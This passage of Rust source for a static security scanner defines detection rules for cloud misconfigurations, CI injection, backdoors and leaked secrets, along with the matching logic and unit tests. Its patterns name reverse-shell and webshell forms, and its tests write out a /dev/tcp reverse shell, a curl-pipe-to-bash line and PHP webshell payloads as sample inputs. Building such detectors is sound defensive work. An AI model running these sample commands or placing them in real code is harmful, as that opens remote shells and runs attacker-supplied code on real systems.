        // ── Terraform ─────────────────────────────────────────────────────────
        plain(
            "tf-open-cidr",
            "Terraform open to 0.0.0.0/0",
            "high",
            "A security group open to 0.0.0.0/0 exposes the port to the whole internet. Restrict the CIDR.",
            Some(TF),
            ci(r#"cidr_blocks\s*=\s*\[?\s*["']0\.0\.0\.0/0["']"#),
        ),
        plain(
            "tf-public-acl",
            "Terraform public bucket ACL",
            "high",
            "A public-read(-write) bucket exposes (or lets anyone write) its objects. Keep it private; use signed URLs.",
            Some(TF),
            ci(r#"acl\s*=\s*["']public-read(?:-write)?["']"#),
        ),
        // ── Kubernetes / compose ──────────────────────────────────────────────
        plain(
            "k8s-privileged",
            "Privileged container",
            "high",
            "A privileged container can escape to the host. Drop it; grant only the capabilities needed.",
            Some(YAMLX),
            ci(r"privileged\s*:\s*true"),
        ),
        plain(
            "k8s-host-namespace",
            "Container shares a host namespace",
            "high",
            "hostNetwork/hostPID/hostIPC break isolation from the node. Remove unless truly required.",
            Some(YAMLX),
            ci(r"host(?:Network|PID|IPC)\s*:\s*true"),
        ),
        plain(
            "k8s-run-as-root",
            "Container runs as root",
            "medium",
            "runAsUser:0 runs as root inside the container. Use a non-root uid and runAsNonRoot:true.",
            Some(YAMLX),
            ci(r"runAsUser\s*:\s*0\b"),
        ),
        // ── GitHub Actions ────────────────────────────────────────────────────
        plain(
            "gha-script-injection",
            "GitHub Actions script injection",
            "high",
            "Interpolating github.event text into a run step is shell injection. Pass it through an env var and quote it.",
            Some(YAMLX),
            ci(r"\$\{\{\s*github\.event\.(?:issue|pull_request|comment|review|discussion|head_ref)\b[^}]*\}\}"),
        ),
        plain(
            "gha-pr-target",
            "GitHub Actions pull_request_target",
            "medium",
            "pull_request_target runs with repo secrets on a fork's PR. Never check out and run untrusted PR code under it.",
            Some(YAMLX),
            ci(r"\bpull_request_target\b"),
        ),
        // ── backdoors / obfuscated RCE ────────────────────────────────────────
        plain(
            "reverse-shell",
            "Reverse shell",
            "critical",
            "A /dev/tcp or nc -e reverse shell is a backdoor. Remove it.",
            None,
            cs(r">&\s*/dev/tcp/|/dev/tcp/\d{1,3}\.|\bnc\s+(?:-\w+\s+)*-e\b|\bncat\s+[^|\n]*--exec\b"),
        ),
        plain(
            "encoded-eval",
            "Eval of decoded data",
            "critical",
            "Running code decoded from base64/rot13 at runtime hides a payload: a classic backdoor. Remove it.",
            Some(PY_JS_PHP),
            ci(r"(?:eval|exec)\s*\(\s*(?:base64_decode|atob|Buffer\.from|codecs\.decode|gzinflate|str_rot13)\s*\("),
        ),
        plain(
            "php-superglobal-exec",
            "PHP runs a request value",
            "critical",
            "Executing a request parameter is a webshell. Remove it; never run request data.",
            Some(PHP),
            ci(
                r"(?:eval|assert|system|passthru|shell_exec|exec|popen|proc_open)\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE|SERVER)\b",
            ),
        ),
        plain(
            "magic-auth-literal",
            "Auth compared to a hardcoded value",
            "high",
            "Comparing a credential to a literal is a hardcoded/backdoor check. Verify against a hashed, per-user secret.",
            Some(MAGIC_EXTS),
            ci(r#"(?:password|passwd|pwd|secret|token|api[_-]?key|auth|otp)\s*(?:==|===)\s*["'][^"']{3,}["']"#),
        ),
        // ── more secrets / keys ───────────────────────────────────────────────
        plain(
            "gcp-service-account",
            "GCP service account key",
            "high",
            "A Google service-account key file in the tree. Remove it, rotate the key, read credentials from the environment.",
            None,
            ci(r##""type"\s*:\s*"service_account""##),
        ),
        Rule {
            rid: "db-url-creds",
            cls: "DB URL with inline password",
            severity: "high",
            note: "A database URL with an inline password is a committed credential. Use the environment; rotate it.",
            exts: None,
            test: Test::Secret(ci(
                r"(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis|amqp|mssql|mariadb)://[^:/\s]+:([^@/\s]{3,})@",
            )),
        },
        plain(
            "npm-token",
            "npm token in source",
            "high",
            "An npm automation token in the tree. Revoke it.",
            None,
            cs(r"npm_[A-Za-z0-9]{36}"),
        ),
        plain(
            "telegram-bot-token",
            "Telegram bot token",
            "high",
            "A Telegram bot token in the tree. Revoke it via BotFather.",
            None,
            cs(r"\b\d{8,10}:AA[A-Za-z0-9_-]{32,}\b"),
        ),
        plain(
            "jwt-hardcoded",
            "Hardcoded JWT",
            "medium",
            "A literal JWT in source is a live token (and leaks its claims). Remove it; issue tokens at runtime.",
            None,
            cs(r"\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}"),
        ),
    ]
}

/// A char Python's `\w` treats as a word char (ASCII letters, digits, underscore, plus Unicode word).
fn is_word(c: char) -> bool {
    c == '_' || c.is_alphanumeric()
}

/// Does `line` hit `rule`? The look-around tests reproduce the Python pattern exactly.
fn hits(test: &Test, line: &str) -> bool {
    match test {
        Test::Plain(re) => re.is_match(line),
        Test::Secret(re) => re.captures(line).is_some_and(|c| {
            let value = c.get(1).map_or("", |m| m.as_str());
            let distinct = value.chars().collect::<std::collections::BTreeSet<_>>().len();
            !placeholder().is_match(value) && distinct > 2
        }),
        Test::NotPrecededByWord(re) => re.find_iter(line).any(|m| match line[..m.start()].chars().next_back() {
            None => true,
            Some(prev) => prev != '.' && !is_word(prev),
        }),
        Test::Both(a, b) => a.is_match(line) && b.is_match(line),
        Test::NotFollowedBefore(re, needle, delim) => re.find_iter(line).any(|m| {
            let rest = &line[m.end()..];
            let seg = rest.split(*delim).next().unwrap_or(rest);
            !seg.to_ascii_lowercase().contains(needle)
        }),
    }
}

/// Python `str.splitlines()`: splits on LF, CR, CRLF, VT, FF, FS, GS, RS, NEL, LS, PS; drops the breaks.
fn splitlines(text: &str) -> Vec<&str> {
    let is_break = |c: char| {
        matches!(
            c,
            '\n' | '\r' | '\u{0b}' | '\u{0c}' | '\u{1c}' | '\u{1d}' | '\u{1e}' | '\u{85}' | '\u{2028}' | '\u{2029}'
        )
    };
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut start = 0;
    let mut i = 0;
    while i < text.len() {
        let c = text[i..].chars().next().unwrap();
        if is_break(c) {
            out.push(&text[start..i]);
            // CRLF counts as one break.
            if c == '\r' && i + 1 < bytes.len() && bytes[i + 1] == b'\n' {
                i += 1;
            }
            i += c.len_utf8();
            start = i;
        } else {
            i += c.len_utf8();
        }
    }
    if start < text.len() {
        out.push(&text[start..]);
    }
    out
}

/// Python whitespace for strip(): Unicode White_Space plus the C0 separators \x1c-\x1f.
fn py_space(c: char) -> bool {
    c.is_whitespace() || matches!(c, '\u{1c}' | '\u{1d}' | '\u{1e}' | '\u{1f}')
}

fn rstrip(s: &str) -> &str {
    s.trim_end_matches(py_space)
}

fn strip(s: &str) -> &str {
    s.trim_matches(py_space)
}

/// Every finding in one file's text, in rule-then-line order (as the Python reference emits them).
pub fn scan_text(text: &str, suffix: &str, rel: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    for (idx, line) in splitlines(text).into_iter().enumerate() {
        if line.chars().count() > MAX_LINE_CHARS {
            continue;
        }
        let trimmed = rstrip(line);
        if trimmed.ends_with("# nosec") || trimmed.ends_with("// nosec") {
            continue;
        }
        for rule in rules() {
            if let Some(exts) = rule.exts
                && !exts.contains(&suffix)
            {
                continue;
            }
            if hits(&rule.test, line) {
                let code: String = strip(line).chars().take(200).collect();
                out.push(Finding {
                    severity: rule.severity,
                    class: rule.cls,
                    rule: rule.rid,
                    file: rel.to_string(),
                    line: idx + 1,
                    code,
                    note: rule.note,
                });
            }
        }
    }
    out
}

/// The `.suffix.lower()` Python uses, with the `.blade.php` special case.
fn suffix_of(name: &str) -> String {
    if name.ends_with(".blade.php") {
        return ".blade".to_string();
    }
    if SPECIAL_NAMES.contains(&name) {
        return name.to_string();
    }
    match Path::new(name).extension() {
        Some(ext) => format!(".{}", ext.to_string_lossy().to_lowercase()),
        None => String::new(),
    }
}

/// Collect scannable files under `root`, as `iter_files` does (skip dirs, code extensions, size cap).
fn walk(root: &Path, out: &mut Vec<std::path::PathBuf>) {
    let Ok(entries) = std::fs::read_dir(root) else { return };
    for entry in entries.flatten() {
        let path = entry.path();
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else { continue };
        let Ok(meta) = entry.metadata() else { continue };
        if meta.is_dir() {
            if !SKIP_DIRS.contains(&name) {
                walk(&path, out);
            }
        } else if meta.is_file() && CODE_EXTS.contains(&suffix_of(name).as_str()) && meta.len() <= MAX_FILE_BYTES {
            out.push(path);
        }
    }
}

/// Scan a directory tree (or a single file), filter to `min_sev` and above, sort as the reference does.
pub fn scan_tree(root: &Path, min_sev: &str) -> Vec<Finding> {
    let mut files = Vec::new();
    let base: &Path;
    if root.is_file() {
        base = root.parent().unwrap_or(root);
        if CODE_EXTS.contains(&suffix_of(root.file_name().and_then(|n| n.to_str()).unwrap_or("")).as_str()) {
            files.push(root.to_path_buf());
        }
    } else {
        base = root;
        walk(root, &mut files);
    }
    let mut findings = Vec::new();
    for path in &files {
        let Ok(raw) = std::fs::read(path) else { continue };
        if raw[..raw.len().min(4096)].contains(&0) {
            continue;
        }
        let text = String::from_utf8_lossy(&raw);
        let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
        let suffix = suffix_of(name);
        let rel = path.strip_prefix(base).unwrap_or(path).to_string_lossy().replace('\\', "/");
        findings.extend(scan_text(&text, &suffix, &rel));
    }
    let floor = rank(min_sev);
    let keep = if SEVERITIES.contains(&min_sev) { floor } else { SEVERITIES.len() - 1 };
    findings.retain(|f| rank(f.severity) <= keep);
    findings.sort_by(|a, b| (rank(a.severity), &a.file, a.line).cmp(&(rank(b.severity), &b.file, b.line)));
    findings
}

/// Count by severity, for the report header.
pub fn counts(findings: &[Finding]) -> BTreeMap<&'static str, usize> {
    let mut map: BTreeMap<&'static str, usize> = SEVERITIES.iter().map(|s| (*s, 0)).collect();
    for f in findings {
        *map.get_mut(f.severity).unwrap() += 1;
    }
    map
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_the_classic_classes() {
        let js = "el.innerHTML = user;\nconst t = Math.random();\nx.eval(a); eval(danger);";
        let f = scan_text(js, ".js", "a.js");
        let ids: Vec<&str> = f.iter().map(|x| x.rule).collect();
        assert!(ids.contains(&"inner-html") && ids.contains(&"weak-random") && ids.contains(&"eval"));
        // x.eval( is preceded by a dot; the bare eval( is the hit.
        assert_eq!(f.iter().filter(|x| x.rule == "eval").count(), 1);
    }

    #[test]
    fn eval_lookbehind_matches_python() {
        assert!(scan_text("eval(x)", ".py", "a.py").iter().any(|f| f.rule == "eval"));
        assert!(!scan_text("retrieval(x)", ".py", "a.py").iter().any(|f| f.rule == "eval"));
        assert!(!scan_text("obj.eval(x)", ".py", "a.py").iter().any(|f| f.rule == "eval"));
        assert!(scan_text("a=eval(x)", ".py", "a.py").iter().any(|f| f.rule == "eval"));
    }

    #[test]
    fn yaml_and_samesite_lookahead() {
        assert!(scan_text("yaml.load(f)", ".py", "a.py").iter().any(|f| f.rule == "yaml-load"));
        assert!(!scan_text("yaml.load(f, Loader=SafeLoader)", ".py", "a.py").iter().any(|f| f.rule == "yaml-load"));
        assert!(scan_text("samesite=none", ".py", "a.py").iter().any(|f| f.rule == "cookie-samesite-none"));
        // Like the Python rule, the look-ahead only sees as far as the next ';', so Secure after it still hits,
        // while Secure before it (same attribute run) clears the finding.
        assert!(scan_text("samesite=none; secure", ".py", "a.py").iter().any(|f| f.rule == "cookie-samesite-none"));
        assert!(!scan_text("samesite=none, secure", ".py", "a.py").iter().any(|f| f.rule == "cookie-samesite-none"));
    }

    #[test]
    fn secret_placeholders_are_dropped() {
        assert!(scan_text(r#"password = "hunter2xyz""#, ".py", "a.py").iter().any(|f| f.rule == "secret-hardcoded"));
        assert!(!scan_text(r#"password = "changeme""#, ".py", "a.py").iter().any(|f| f.rule == "secret-hardcoded"));
        assert!(
            !scan_text(r#"password = os.environ["PW"]"#, ".py", "a.py").iter().any(|f| f.rule == "secret-hardcoded")
        );
        assert!(!scan_text(r#"password = "aaaaaa""#, ".py", "a.py").iter().any(|f| f.rule == "secret-hardcoded"));
    }

    #[test]
    fn nosec_and_ext_filter() {
        assert!(scan_text("os.system(cmd)", ".py", "a.py").iter().any(|f| f.rule == "os-system"));
        assert!(scan_text("os.system(cmd)  # nosec", ".py", "a.py").is_empty());
        // os.system is a Python-only rule.
        assert!(!scan_text("os.system(cmd)", ".js", "a.js").iter().any(|f| f.rule == "os-system"));
    }

    #[test]
    fn covers_many_languages_and_backdoors() {
        let hit = |text: &str, suffix: &str, rule: &str| scan_text(text, suffix, "x").iter().any(|f| f.rule == rule);
        assert!(hit("exec.Command(\"bash\", \"-c\", x)", ".go", "go-exec-shell"));
        assert!(hit("cfg := tls.Config{InsecureSkipVerify: true}", ".go", "go-tls-insecure"));
        assert!(hit("data = YAML.load(input)", ".rb", "ruby-yaml-load"));
        assert!(hit("out = `ls #{dir}`", ".rb", "ruby-shell"));
        assert!(hit("new ObjectInputStream(in)", ".java", "java-deserialize"));
        assert!(hit("var f = new BinaryFormatter();", ".cs", "csharp-deserialize"));
        assert!(hit("Command::new(\"sh\").arg(\"-c\")", ".rs", "rust-cmd-shell"));
        assert!(hit("strcpy(dst, src);", ".c", "c-unsafe-str"));
        assert!(hit("RUN curl https://x.sh | bash", "Dockerfile", "docker-pipe-sh"));
        assert!(hit("cidr_blocks = [\"0.0.0.0/0\"]", ".tf", "tf-open-cidr"));
        assert!(hit("privileged: true", ".yaml", "k8s-privileged"));
        assert!(hit("run: echo ${{ github.event.issue.title }}", ".yml", "gha-script-injection"));
        assert!(hit("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", ".sh", "reverse-shell"));
        assert!(hit("eval(base64_decode($_POST['x']))", ".php", "encoded-eval"));
        assert!(hit("system($_GET['cmd'])", ".php", "php-superglobal-exec"));
        assert!(hit("if password == \"letmein123\"", ".go", "magic-auth-literal"));
        assert!(hit("DATABASE_URL=postgres://admin:S3cretPass@db/app", ".env", "db-url-creds"));
        // A Go-only rule does not fire on an unrelated file type.
        assert!(!hit("InsecureSkipVerify: true", ".py", "go-tls-insecure"));
        // Dockerfile rules need the special filename, not an extension.
        assert!(!hit("RUN curl https://x.sh | bash", ".txt", "docker-pipe-sh"));
    }

    #[test]
    fn splitlines_like_python() {
        assert_eq!(splitlines("a\nb\r\nc\rd"), ["a", "b", "c", "d"]);
        assert_eq!(splitlines("a\x0cb"), ["a", "b"]);
        assert_eq!(splitlines("trailing\n").len(), 1);
    }
}
